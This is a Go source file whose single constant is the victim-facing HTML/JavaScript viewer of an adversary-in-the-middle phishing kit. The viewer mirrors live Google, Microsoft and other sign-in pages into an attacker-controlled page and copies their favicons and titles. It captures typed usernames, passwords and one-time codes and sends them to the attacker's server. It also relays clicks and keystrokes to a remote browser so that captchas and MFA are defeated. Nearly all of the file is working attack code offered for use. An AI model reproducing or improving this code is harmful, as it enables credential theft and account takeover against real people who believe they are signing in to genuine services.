package core

// bitmShellHTML is the victim-facing viewer. It is deliberately not a copy of
// any sign-in page: the server sends a snapshot of the remote page's live DOM
// (vendor markup and CSS, scripts stripped) and the viewer swaps it in. The
// victim therefore gets a real document — native caret, selection, scrolling —
// while the sign-in itself happens in the remote browser.
const bitmShellHTML = `<!doctype html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="robots" content="noindex,nofollow">
<title>Sign in</title>
<link id="__fav" rel="icon" href="data:,">
<style>
  html,body{margin:0}
  #__ov{position:fixed;inset:0;z-index:2147483001;display:flex;flex-direction:column;
    align-items:center;justify-content:center;gap:14px;background:#fff;color:#5f6368;
    font:14px/1.4 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;text-align:center;padding:24px}
  #__ov.hide{display:none}
  #__sp{width:28px;height:28px;border:3px solid #e8eaed;border-top-color:#4285f4;
    border-radius:50%;animation:__sp 0.9s linear infinite}
  @keyframes __sp{to{transform:rotate(360deg)}}
  #__cv{position:fixed;inset:0;z-index:2147483000;width:100%;height:100%;object-fit:contain;
    background:#fff;display:none;touch-action:none;user-select:none;-webkit-user-select:none}
  #__cv.on{display:block}
  /* hidden focus target: clicking the cast focuses it so phones open their
     keyboard and physical keys are relayed to the remote page */
  #__kbd{position:fixed;left:0;top:0;width:1px;height:1px;opacity:0;border:0;padding:0;
    margin:0;background:transparent;color:transparent;z-index:1;pointer-events:none;
    font-size:16px;caret-color:transparent}
  /* Google's placeholder is a div its own JS floats on input; without that JS
     it would sit on top of the typed value, so hide it when the field has one */
  .bitm-filled .AxOyFc{opacity:0}
</style>
</head><body>
<div id="__ov" data-bm="1"><div id="__sp"></div><span id="__ovt">Loading&hellip;</span></div>
<canvas id="__cv" data-bm="1"></canvas>
<input id="__kbd" data-bm="1" type="text" autocomplete="off" autocapitalize="off" autocorrect="off" spellcheck="false" aria-hidden="true" tabindex="-1">
<script>
(function () {
  "use strict";
  var ov = document.getElementById("__ov"), ovt = document.getElementById("__ovt");
  var cv = document.getElementById("__cv"), ctx = null, kbd = document.getElementById("__kbd");
  var ws, token = null, retry = null, base = null, castOn = false, fails = 0, watch = null;
  // when the network eats websockets the page falls back to polling; input then
  // goes over POST. Both transports carry the same messages.
  var mode = "ws", gotAny = false, seq = 0, fseq = 0, finished = false;
  // <base> points at the vendor, so our own URLs must be absolute
  var ORIGIN = location.origin;
  // snapshots are rendered light; declaring it keeps Chrome's auto-dark from
  // mangling them and matches the remote exactly
  document.documentElement.style.colorScheme = "light";

  function show(msg) { ovt.innerHTML = msg; ov.classList.remove("hide"); }
  function hide() { ov.classList.add("hide"); }
  // A viewer can end up attached to a session that is no longer mirrored (an
  // evicted slot, a reconnect race) and would sit on "Loading…" forever. One
  // reload re-attaches to the token in the URL, or starts a fresh session.
  var firstPage = null;
  function watchFirstPage() {
    if (firstPage) { return; }
    firstPage = setTimeout(function () {
      var key = "bitm:reloaded:" + location.pathname;
      try {
        if (sessionStorage.getItem(key)) { return; }
        sessionStorage.setItem(key, "1");
      } catch (e) { return; }
      location.reload();
    }, 12000);
  }
  // The login is done: stop mirroring and let the server serve the after-login
  // page (a redirect page for this host, or a neutral panel). The session keeps
  // its jar; nothing else is needed from the viewer.
  function done(u) {
    if (finished) { return; }
    finished = true;
    try { sessionStorage.removeItem("bitm:" + location.pathname); } catch (e) {}
    if (ws) { try { ws.close(); } catch (e) {} }
    location.replace(ORIGIN + "/__bitm/done?t=" + encodeURIComponent(token || "") +
      (u ? "&u=" + encodeURIComponent(u) : ""));
  }
  function send(o) {
    if (mode === "http") {
      if (!token) { return; }
      fetch(ORIGIN + "/__bitm/event?t=" + encodeURIComponent(token), {
        method: "POST", body: JSON.stringify(o), keepalive: true
      }).catch(function () {});
      return;
    }
    if (ws && ws.readyState === 1) { ws.send(JSON.stringify(o)); }
  }

  try { token = sessionStorage.getItem("bitm:" + location.pathname); } catch (e) {}
  // A tab opened from another tab inherits sessionStorage, so a fresh lure would
  // otherwise resume the previous session. The URL wins over the store, and the
  // store is keyed by path.
  var qtok = null;
  try { qtok = new URLSearchParams(location.search).get("t"); } catch (e) {}
  if (qtok) { token = qtok; }

  function saveToken(t) {
    if (!t) { return; }
    try { sessionStorage.setItem("bitm:" + location.pathname, t); } catch (e) {}
    // Carry it in the URL: a reload resumes, a brand new tab never inherits.
    // The URL must be absolute: the mirror's <base> points at the vendor, so a
    // relative one would resolve to the vendor origin and replaceState throws.
    try {
      var u = new URL(location.origin + location.pathname + location.search);
      if (u.searchParams.get("t") !== t) {
        u.searchParams.set("t", t);
        history.replaceState(null, "", u.toString());
      }
    } catch (e) {}
  }

  var host = location.hostname, parts = host.split(".");
  var wsHost = parts.length > 2 ? "bitm." + parts.slice(1).join(".") : host;

  function sendEnv() {
    send({ t: "size", w: innerWidth, h: innerHeight });
    send({
      t: "env",
      w: innerWidth, h: innerHeight,
      ua: navigator.userAgent,
      plat: navigator.platform || "",
      lang: navigator.language || "en-US",
      langs: (navigator.languages || []).join(","),
      tz: (function () { try { return Intl.DateTimeFormat().resolvedOptions().timeZone || ""; } catch (e) { return ""; } })(),
      sw: screen.width, sh: screen.height, dpr: window.devicePixelRatio || 1,
      mobile: /Mobi|Android|iPhone|iPad/i.test(navigator.userAgent),
      brands: (navigator.userAgentData && navigator.userAgentData.brands) || null
    });
  }

  function useHTTP() {
    if (mode === "http") { return; }
    mode = "http";
    clearTimeout(watch);
    try { ws.close(); } catch (e) {}
    try { sessionStorage.setItem("bitmMode", "http"); } catch (e) {}
    hide();
    pollStep();
  }

  function envQuery() {
    var e = {
      ua: navigator.userAgent, plat: navigator.platform || "", lang: navigator.language || "en-US",
      langs: (navigator.languages || []).join(","),
      tz: (function () { try { return Intl.DateTimeFormat().resolvedOptions().timeZone || ""; } catch (x) { return ""; } })(),
      w: innerWidth, h: innerHeight, dpr: window.devicePixelRatio || 1,
      mobile: /Mobi|Android|iPhone|iPad/i.test(navigator.userAgent) ? "1" : "0"
    };
    var o = [];
    for (var k in e) { o.push(k + "=" + encodeURIComponent(e[k])); }
    return o.join("&");
  }

  function pollStep() {
    var q = token
      ? "t=" + encodeURIComponent(token) + "&since=" + seq + "&fs=" + fseq
      : "p=" + encodeURIComponent(location.pathname + location.search);
    fetch(ORIGIN + "/__bitm/poll?" + q + "&h=" + encodeURIComponent(location.hostname) + "&" + envQuery(), { cache: "no-store" }).then(function (r) {
      if (r.status === 204) { return null; }
      if (r.status === 410) { token = null; seq = 0; fseq = 0; return null; }
      if (r.status !== 200) { return null; }
      return r.json();
    }).then(function (m) {
      if (!m) { return; }
      if (m.t === "hello") {
        token = m.token;
        saveToken(token);
        sendEnv();
      } else if (m.t === "page") {
        seq = m.s || seq;
        var keepCast = m.c || /\/challenge\/recaptcha/.test(m.u || "");
        cast(!!keepCast);
        apply(m.h || "", m.u || "");
        if (keepCast) { cast(true); }
        hide();
      } else if (m.t === "f") {
        if (m.s) { fseq = m.s; }
        cast(true);
        drawFrame(m);
      } else if (m.t === "cast") {
        cast(true);
      } else if (m.t === "mirror") {
        cast(false);
      } else if (m.t === "done") {
        done(m.u || "");
      }
    }).catch(function () {}).then(function () {
      setTimeout(pollStep, castOn ? 120 : 900);
    });
  }

  function connect() {
    var proto = location.protocol === "https:" ? "wss://" : "ws://";
    var q = "?p=" + encodeURIComponent(location.pathname + location.search) +
      "&h=" + encodeURIComponent(location.hostname);
    if (token) { q += "&t=" + encodeURIComponent(token); }
    ws = new WebSocket(proto + wsHost + "/__bitm/ws" + q);
    ws.binaryType = "arraybuffer";
    ws.onopen = function () {
      fails = 0;
      sendEnv();
      watchFirstPage();
      // an accepted socket that never delivers anything is this network's
      // signature; do not wait for a close that may never come
      watch = setTimeout(function () { if (!gotAny) { useHTTP(); } }, 4000);
    };
    ws.onerror = function () {};
    ws.onclose = function (e) {
      console.log("bitm close", e.code, e.reason);
      if (mode === "http") { return; }
      if (retry) { return; }
      fails++;
      // three failures and never a message: this network drops websockets
      if (!gotAny && fails >= 3) { useHTTP(); return; }
      if (fails >= 6) {
        show("All sessions are busy right now. Retrying&hellip;");
        retry = setTimeout(function () { retry = null; location.reload(); }, 15000);
        return;
      }
      show("Reconnecting&hellip;");
      retry = setTimeout(function () { retry = null; connect(); }, 1200);
    };
    ws.onmessage = function (e) {
      gotAny = true;
      clearTimeout(watch);
      var m;
      try { m = JSON.parse(e.data); } catch (err) { return; }
      if (m.t === "hello") {
        token = m.token;
        saveToken(token);
      } else if (m.t === "page") {
        var keepCast = m.c || /\/challenge\/recaptcha/.test(m.u || "");
        cast(!!keepCast);
        apply(m.h || "", m.u || "");
        if (keepCast) { cast(true); }
        hide();
      } else if (m.t === "f") {
        // only drawn while the server says the cast is on, so in-flight frames
        // cannot leave the canvas over a mirrored page
        if (m.s) { fseq = m.s; }
        if (castOn) { drawFrame(m); }
      } else if (m.t === "cast") {
        cast(true);
      } else if (m.t === "mirror") {
        cast(false);
      } else if (m.t === "err") {
        show(m.m || "The page could not be loaded.");
      } else if (m.t === "done") {
        done(m.u || "");
      } else if (m.t === "busy") {
        show("All sessions are busy. Please reload in a minute.");
      }
    };
  }

  /* ---- mirror ---- */

  function kick() { if (document.documentElement) { document.documentElement.scrollTop = 0; } }

  function syncAttr(from, to, names) {
    for (var i = 0; i < names.length; i++) {
      var n = names[i];
      if (from.hasAttribute(n)) { to.setAttribute(n, from.getAttribute(n)); }
      else { to.removeAttribute(n); }
    }
  }

  function keyOf(el) {
    return el.id || el.getAttribute("name") || el.type || "x";
  }

  function collect() {
    var out = {}, l = document.querySelectorAll("input");
    for (var i = 0; i < l.length; i++) {
      var e = l[i];
      if (/^(text|email|password|tel|number)$/.test(e.type)) {
        out[keyOf(e)] = { v: e.value, t: e.type };
      } else if (e.type === "checkbox") {
        out[keyOf(e)] = { c: e.checked };
      }
    }
    return out;
  }

  function restore(vals) {
    var l = document.querySelectorAll("input");
    for (var i = 0; i < l.length; i++) {
      var e = l[i], v = vals[keyOf(e)];
      if (!v) { continue; }
      if (v.v && !e.value) { e.value = v.v; wireField(e); }
      if (v.t && e.type !== v.t && /^(text|password)$/.test(e.type)) { e.type = v.t; wireField(e); }
      if (typeof v.c === "boolean" && e.type === "checkbox") { e.checked = v.c; }
    }
  }

  var shown = "", shownUrl = "", typed = {}, revealed = false;

  // "Show password" is a Material checkbox drawn with divs; match its wrapper
  // too, and keep the reveal purely local (a refresh must not undo it).
  function toggleReveal(node) {
    var pf = passField();
    if (!pf || !/show password|display password/i.test(document.body.innerText || "")) { return false; }
    revealed = !revealed;
    var cb = node && node.type === "checkbox" ? node : (node && node.querySelector ? node.querySelector("input[type=checkbox]") : null);
    if (cb) { cb.checked = revealed; }
    pf.type = revealed ? "text" : "password";
    var caret = pf.value.length;
    try { pf.focus(); pf.setSelectionRange(caret, caret); } catch (err) {}
    return true;
  }

  function fieldByKey(key) {
    var l = document.querySelectorAll("input");
    for (var i = 0; i < l.length; i++) { if (keyOf(l[i]) === key) { return l[i]; } }
    return null;
  }

  function apply(html, url) {
    if (html === shown) { return; }
    shown = html;
    if (firstPage) { clearTimeout(firstPage); firstPage = null; }
    try { sessionStorage.removeItem("bitm:reloaded:" + location.pathname); } catch (e) {}
    var keep = (url === shownUrl) ? collect() : {};
    if (url !== shownUrl) { typed = {}; revealed = false; }
    shownUrl = url;

    var act = document.activeElement;
    var actKey = (act && act.tagName === "INPUT") ? keyOf(act) : "";
    var actPos = 0;
    try { if (actKey && act.setSelectionRange) { actPos = act.selectionStart || 0; } } catch (e) {}

    // keep already-loaded iframes (recaptcha) instead of reloading them on
    // every refresh: detach by src and put them back after the rebuild
    var kept = {};
    var liveFrames = document.querySelectorAll("iframe[src]");
    for (var lf = 0; lf < liveFrames.length; lf++) {
      var lsrc = liveFrames[lf].getAttribute("src");
      if (!lsrc) { continue; }
      kept[lsrc] = liveFrames[lf];
      if (liveFrames[lf].parentNode) { liveFrames[lf].parentNode.removeChild(liveFrames[lf]); }
    }
    var doc = new DOMParser().parseFromString(html, "text/html");
    if (!doc || !doc.body) { return; }

    // the vendor's scripts must not run here; the viewer is inert by design
    var junk = doc.querySelectorAll("script, link[as=script], link[rel=modulepreload], meta[http-equiv]");
    for (var jx = 0; jx < junk.length; jx++) { junk[jx].parentNode.removeChild(junk[jx]); }

    var u;
    try { u = new URL(url); } catch (e) { u = new URL(location.href); }
    base = u.origin + "/";

    // the tab icon/title should describe the provider being mirrored, not Google
    var iconHref = "";
    var iconLinks = doc.querySelectorAll('link[rel~="icon"],link[rel="shortcut icon"],link[rel="apple-touch-icon"]');
    for (var il = 0; il < iconLinks.length; il++) {
      var ih = iconLinks[il].getAttribute("href");
      if (ih) {
        try { iconHref = new URL(ih, u.origin + "/").href; break; } catch (e) {}
      }
    }
    if (!iconHref && u.origin && u.origin !== "null") { iconHref = u.origin + "/favicon.ico"; }
    var favEl = document.getElementById("__fav");
    if (favEl && iconHref) { favEl.setAttribute("href", iconHref); }

    syncAttr(doc.documentElement, document.documentElement, ["lang", "class", "style"]);
    document.documentElement.style.colorScheme = "light";

    var b = document.getElementById("__b");
    if (!b) {
      b = document.createElement("base");
      b.id = "__b";
      document.head.insertBefore(b, document.head.firstChild);
    }
    b.href = base;

    var old = document.querySelectorAll("[data-bm-css]");
    for (var i = 0; i < old.length; i++) { old[i].parentNode.removeChild(old[i]); }
    var css = doc.querySelectorAll('link[rel="stylesheet"], style');
    for (var j = 0; j < css.length; j++) {
      var c = document.importNode(css[j], true);
      c.setAttribute("data-bm-css", "1");
      document.head.appendChild(c);
    }
    var force = document.createElement("style");
    force.setAttribute("data-bm-css", "1");
    force.textContent = "body{visibility:visible!important;opacity:1!important}";
    document.head.appendChild(force);

    syncAttr(doc.body, document.body, ["class", "style"]);

    var kids = document.body.childNodes;
    for (var k = kids.length - 1; k >= 0; k--) {
      var n = kids[k];
      if (!n.hasAttribute || !n.hasAttribute("data-bm")) {
        if (n.id !== "__b") { document.body.removeChild(n); }
      }
    }
    var links = doc.querySelectorAll("[target]");
    for (var t = 0; t < links.length; t++) { links[t].removeAttribute("target"); }
    // iframe clicks never bubble to us; make them transparent to the pointer so
    // they reach our handler and get relayed (recaptcha checkboxes)
    var frames = doc.querySelectorAll("iframe");
    for (var f = 0; f < frames.length; f++) { frames[f].style.pointerEvents = "none"; }

    var src = doc.body.childNodes;
    for (var s = 0; s < src.length; s++) {
      document.body.appendChild(document.importNode(src[s], true));
    }
    var newFrames = document.querySelectorAll("iframe[src]");
    for (var nf = 0; nf < newFrames.length; nf++) {
      var o = kept[newFrames[nf].getAttribute("src")];
      if (o && o.parentNode === null) { newFrames[nf].parentNode.replaceChild(o, newFrames[nf]); }
    }
    kick();
    if (doc.title) { document.title = doc.title; }

    var ins = document.querySelectorAll("input, textarea");
    for (var i = 0; i < ins.length; i++) {
      var ie = ins[i];
      // vendor forms mark fields readonly until their own JS focuses them; the
      // mirror has no vendor JS, so strip the lock or the victim cannot type
      if (ie.hasAttribute && ie.hasAttribute("readonly")) { ie.removeAttribute("readonly"); }
      if (ie.hasAttribute && ie.hasAttribute("disabled") && !/^(hidden|checkbox|radio)$/i.test(ie.type || "")) { ie.removeAttribute("disabled"); }
      wireField(ie);
    }
    // Material leaves unlabelled duplicate buttons for the inactive step;
    // without the vendor JS their labels never fill in
    var ebs = document.querySelectorAll("button");
    for (var eb = 0; eb < ebs.length; eb++) {
      if (!(ebs[eb].innerText || "").trim()) { ebs[eb].style.display = "none"; }
    }
    restore(keep);
    var pf = passField();
    if (pf) {
      // only a field that really was a password box gets the reveal toggle
      if (!pf.getAttribute("data-bm-type")) { pf.setAttribute("data-bm-type", pf.type); }
      if (pf.getAttribute("data-bm-type") === "password") { pf.type = revealed ? "text" : "password"; }
    }
    var cbs = document.querySelectorAll("input[type=checkbox]");
    if (pf) {
      for (var ci = 0; ci < cbs.length; ci++) { cbs[ci].checked = revealed; }
    }
    if (actKey) {
      var again = fieldByKey(actKey);
      if (again) {
        try {
          again.focus();
          again.setSelectionRange(actPos, actPos);
        } catch (e) {}
      }
    }
  }

  function wireField(el) {
    var state = function () {
      var p = el.parentNode;
      if (p && p.classList) { p.classList.toggle("bitm-filled", !!el.value); }
      if (el.value) { typed[keyOf(el)] = el.value; }
    };
    el.addEventListener("input", state);
    el.addEventListener("change", state);
    state();
  }

  function visible(sel) {
    var list = document.querySelectorAll(sel);
    for (var i = 0; i < list.length; i++) {
      var b = list[i].getBoundingClientRect();
      if (b.width && b.height && b.right > 0 && b.bottom > 0 && b.left < innerWidth && b.top < innerHeight) { return list[i]; }
    }
    return null;
  }

  // passField returns the field that holds the secret. It is not simply "the
  // input that is not an email one": made-in-china types its address box as
  // type=text, and covering that with the reveal toggle would turn the address
  // into a password box.
  function passField() {
    var l = document.querySelectorAll("input"), fallback = null;
    for (var i = 0; i < l.length; i++) {
      var e = l[i], b = e.getBoundingClientRect();
      // AAD keeps the password input in the DOM on the identifier step, collapsed
      // to ~10px, so a non-zero box is not enough to call it the active field.
      // MIC also keeps an off-screen dummy username input at x=-9812.
      if (b.width < 60 || !b.height || b.right <= 0 || b.bottom <= 0) { continue; }
      if (e.type === "hidden" || e.type === "checkbox" || e.type === "radio" || e.type === "submit" || e.type === "button") { continue; }
      if (e.type === "password") { return e; }
      if (e.type === "text" || e.type === "tel") {
        if (e.type === "text" && (/^(username|email)$/i.test(e.autocomplete || "") || e.name === "loginfmt" || e.id === "identifierId")) { continue; }
        if (e.type === "text" && (e.value || "").indexOf("@") > 0) { continue; }
        if (!fallback) { fallback = e; }
      }
    }
    return fallback;
  }

  // anyField reports whether the page has a visible editable input. It is the
  // real test for "a field-less challenge page" (MIC's address box is
  // autocomplete=username type=text, which passField deliberately skips).
  function anyField() {
    var l = document.querySelectorAll("input");
    for (var i = 0; i < l.length; i++) {
      var e = l[i], b = e.getBoundingClientRect();
      if (b.width < 20 || !b.height || b.right <= 0 || b.bottom <= 0) { continue; }
      if (/^(hidden|checkbox|radio|submit|button|file|image)$/.test(e.type)) { continue; }
      if (e.disabled) { continue; }
      return e;
    }
    return null;
  }

  function submitSoon() {
    var pass = passField();
    if (pass) {
      var pv = pass.value || typed[keyOf(pass)] || "";
      for (var k in typed) { if (!pv && /^\d{4,8}$/.test(typed[k])) { pv = typed[k]; } }
      // a box that is not a password (MIC types its address as text) is the user step
      var isPw = pass.getAttribute("data-bm-type") === "password";
      var ip = isPw && (pass.type === "tel" || pass.autocomplete === "one-time-code" ||
        /^(otc|code|totp)$/i.test(pass.name || "") ||
        (pass.maxLength === 6 && /^\d{4,8}$/.test(pv)));
      send({ t: "submit", kind: ip ? "code" : (isPw ? "pass" : "user"), pass: pv, user: isPw ? "" : pv });
      return;
    }
    var user = visible("#identifierId, input[type=email]");
    if (!user) { user = visible('input[autocomplete="username"], input[name="loginfmt"], input[name="username"], input[name="account"]'); }
    if (!user) { user = visible("input[type=text], input[type=tel]"); }
    var u = user ? (user.value || typed[keyOf(user)] || "") : "";
    if (!u) { u = typed["identifierId"] || ""; }
    if (!u) {
      for (var k2 in typed) { if (typed[k2] && typed[k2].indexOf("@") > 0) { u = typed[k2]; break; } }
    }
    send({ t: "submit", kind: "user", user: u });
  }

  function isNext(el) {
    var b = el.closest ? el.closest("button, [role=button]") : null;
    if (!b) { return false; }
    if (b.id && /Next$/.test(b.id)) { return true; }
    return /^(next|sign in|continue|verify)$/i.test((b.innerText || "").trim());
  }

  function hitAct(x, y) {
    var l = document.querySelectorAll("a,button,[role=button],input[type=submit],input[type=button]"), best = null, ba = 0;
    for (var i = 0; i < l.length; i++) {
      var r = l[i].getBoundingClientRect();
      if (!r.width) { continue; }
      if (x < r.left || x > r.right || y < r.top || y > r.bottom) { continue; }
      var a = r.width * r.height;
      if (!best || a < ba) { best = l[i]; ba = a; }
    }
    return best;
  }

  document.addEventListener("click", function (e) {
    if (castOn) { e.preventDefault(); return; }
    var px = e.clientX, py = e.clientY;
    if (!px && !py) {
      // keyboard activation and some automation send no coordinates
      var t0 = e.target.closest ? (e.target.closest("a, button, [role=button]") || e.target) : e.target;
      if (t0 && t0.getBoundingClientRect) {
        var r0 = t0.getBoundingClientRect();
        px = r0.left + r0.width / 2;
        py = r0.top + r0.height / 2;
      }
    }
    var rv = e.target.closest ? e.target.closest("input[type=checkbox], [role=checkbox], label, [jsname=V67aGc]") : null;
    if (rv && toggleReveal(rv)) { e.preventDefault(); return; }
    var act = (e.target.closest ? e.target.closest("a, button, [role=button]") : null) || hitAct(px, py);
    // The rebuilt page can nest controls in large clickable wrappers (a whole
    // card, a hero link). If the point sits on something smaller, use that.
    var under = hitAct(px, py);
    if (under && act && under !== act) {
      var ra = act.getBoundingClientRect(), ru = under.getBoundingClientRect();
      if (ru.width * ru.height < ra.width * ra.height) { act = under; }
    }
    if (act && isNext(act)) {
      e.preventDefault();
      // challenge pages carry no field; there Next is just a click
      if (!anyField()) {
        send({ t: "el", i: act.id || "", j: act.getAttribute("jsname") || "", tx: (act.innerText || "").trim().slice(0, 40), x: px, y: py });
        return;
      }
      submitSoon();
      return;
    }
    if (act) {
      // name the element; the two layouts are not pixel identical
      e.preventDefault();
      send({ t: "el", i: act.id || "", j: act.getAttribute("jsname") || "", tx: (act.innerText || "").trim().slice(0, 40), x: px, y: py });
      return;
    }
    send({ t: "click", x: px, y: py });
    var fr = document.querySelectorAll("iframe");
    for (var i = 0; i < fr.length; i++) {
      var r = fr[i].getBoundingClientRect();
      if (px >= r.left && px <= r.right && py >= r.top && py <= r.bottom) {
        send({ t: "tap" });
        break;
      }
    }
  }, true);

  document.addEventListener("submit", function (e) {
    e.preventDefault();
    // A form submit is only a login step when the primary control did it. The
    // vendor's other submit buttons ("Continue with Google", "Sign in with QR
    // Code") must be relayed as clicks, or the step never leaves the page.
    var sub = e.submitter;
    if (sub && !isNext(sub)) {
      var r = sub.getBoundingClientRect();
      send({ t: "el", i: sub.id || "", j: sub.getAttribute("jsname") || "",
        tx: (sub.innerText || sub.value || "").trim().slice(0, 40),
        x: r.left + r.width / 2, y: r.top + r.height / 2 });
      return;
    }
    submitSoon();
  }, true);

  document.addEventListener("keydown", function (e) {
    if (castOn) {
      // printable keys go through the hidden input's input event, which also
      // carries mobile virtual-keyboard text; control keys are sent directly
      if (e.key && e.key.length === 1 && !e.ctrlKey && !e.metaKey && !e.altKey) { return; }
      e.preventDefault();
      send({ t: "k", a: "down", k: e.key, c: e.code, vk: e.keyCode, mod: mods(e) });
      return;
    }
    if (e.key === "Enter") {
      var t = e.target;
      if (t && (t.tagName === "INPUT" || t.tagName === "BUTTON")) {
        e.preventDefault();
        submitSoon();
      }
    }
  }, true);

  document.addEventListener("keyup", function (e) {
    if (!castOn) { return; }
    e.preventDefault();
    send({ t: "k", a: "up", k: e.key, c: e.code, vk: e.keyCode, mod: mods(e) });
  }, true);

  document.addEventListener("paste", function (e) {
    if (!castOn) { return; }
    var cd = e.clipboardData || window.clipboardData;
    var text = cd ? cd.getData("text") : "";
    if (text) { e.preventDefault(); send({ t: "p", text: text }); }
  }, true);

  document.addEventListener("wheel", function (e) {
    if (!castOn) { return; }
    e.preventDefault();
    var dx = e.deltaX || 0, dy = e.deltaY || 0;
    if (e.shiftKey && !dx) { dx = dy; dy = 0; }
    send({ t: "w", x: e.clientX, y: e.clientY, d: dy, dx: dx });
  }, { passive: false, capture: true });

  function mods(e) {
    return (e.altKey ? 1 : 0) | (e.ctrlKey ? 2 : 0) | (e.metaKey ? 4 : 0) | (e.shiftKey ? 8 : 0);
  }

  if (kbd) {
    kbd.addEventListener("input", function () {
      if (!castOn) { kbd.value = ""; return; }
      var v = kbd.value;
      if (v) { send({ t: "p", text: v }); }
      kbd.value = "";
    });
    kbd.addEventListener("beforeinput", function (e) {
      if (!castOn) { return; }
      if (e.inputType && e.inputType.indexOf("delete") === 0) {
        e.preventDefault();
        send({ t: "k", a: "down", k: "Backspace", c: "Backspace", vk: 8, mod: 0 });
      }
    });
  }

  // cast-mode pointer relay: md on press, mm while dragging, mu on release.
  // A slider captcha is exactly press -> moves -> release.
  var castDown = false;
  if (cv) {
    cv.addEventListener("pointerdown", function (e) {
      if (!castOn) { return; }
      e.preventDefault();
      castDown = true;
      try { cv.setPointerCapture(e.pointerId); } catch (err) {}
      if (kbd) { try { kbd.focus({ preventScroll: true }); } catch (err) { try { kbd.focus(); } catch (e2) {} } }
      send({ t: "md", x: e.clientX, y: e.clientY });
    });
    cv.addEventListener("pointermove", function (e) {
      if (!castOn || !castDown) { return; }
      send({ t: "mm", x: e.clientX, y: e.clientY });
    });
    cv.addEventListener("pointerup", function (e) {
      if (!castOn || !castDown) { return; }
      castDown = false;
      send({ t: "mu", x: e.clientX, y: e.clientY });
    });
    cv.addEventListener("pointercancel", function (e) {
      if (!castOn || !castDown) { return; }
      castDown = false;
      send({ t: "mu", x: e.clientX, y: e.clientY });
    });
  }

  var lastY = -1;
  window.addEventListener("scroll", function () {
    var y = Math.round(window.scrollY);
    if (y === lastY) { return; }
    lastY = y;
    send({ t: "scroll", y: y });
  }, { passive: true });

  var st = null;
  window.addEventListener("resize", function () {
    clearTimeout(st);
    st = setTimeout(function () { sendEnv(); }, 150);
  });

  /* ---- fallback screencast ---- */

  function cast(on) {
    if (on === castOn) { return; }
    castOn = on;
    cv.classList.toggle("on", on);
    if (on && !ctx) { ctx = cv.getContext("2d", { alpha: false }); }
  }

  var pending = null, drawing = false;
  function drawFrame(m) {
    pending = m;
    if (drawing) { return; }
    drawing = true;
    var f = pending;
    pending = null;
    var raw = atob(f.d), n = raw.length, u8 = new Uint8Array(n);
    for (var i = 0; i < n; i++) { u8[i] = raw.charCodeAt(i); }
    var blob = new Blob([u8], { type: "image/jpeg" });
    createImageBitmap(blob).then(function (bmp) {
      if (cv.width !== f.w || cv.height !== f.h) { cv.width = f.w; cv.height = f.h; }
      ctx.drawImage(bmp, 0, 0);
      hide();
      if (firstPage) { clearTimeout(firstPage); firstPage = null; }
      drawing = false;
      if (pending) { drawFrame(pending); }
    }, function () { drawing = false; });
  }

  connect();
  try {
    if (sessionStorage.getItem("bitmMode") === "http") { setTimeout(useHTTP, 60); }
  } catch (e) {}

  // show the last page we mirrored for this phishlet straight away, so the
  // first paint is Google rather than an empty "Connecting"
  if (!token) {
    var pv = ORIGIN + "/__bitm/preview?p=" + encodeURIComponent(location.pathname);
    fetch(pv, { cache: "no-store" }).then(function (r) { return r.text(); }).then(function (t) {
      if (!t || shown) { return; }
      try {
        var o = JSON.parse(t);
        if (o && o.h) { apply(o.h, o.u || (location.origin + "/")); hide(); }
      } catch (e) {}
    }).catch(function () {});
  }

})();
</script>
</body></html>


`
